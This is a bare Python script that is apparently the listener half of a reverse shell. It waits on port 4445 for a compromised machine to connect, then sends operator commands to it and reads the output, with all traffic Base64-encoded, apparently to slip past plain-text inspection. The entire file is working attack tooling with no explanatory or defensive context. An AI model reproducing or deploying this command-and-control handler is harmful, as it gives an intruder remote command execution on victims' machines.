import socket
import base64

HOST = "0.0.0.0"
PORT = 4445

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
s.bind((HOST, PORT))
s.listen(1)
print("[*] Listening on port 4445 (Base64 mode)...")
conn, addr = s.accept()
print(f"[+] Connection from {addr}")

while True:
    try:
        cmd = input("shell_b64> ")
        if cmd.lower() == "exit":
            conn.send(base64.b64encode(b"exit\n"))
            break
        encoded_cmd = base64.b64encode((cmd + "\n").encode())
        conn.send(encoded_cmd)
        response = conn.recv(4096)
        decoded = base64.b64decode(response).decode()
        print(decoded)
    except Exception:
        break

conn.close()
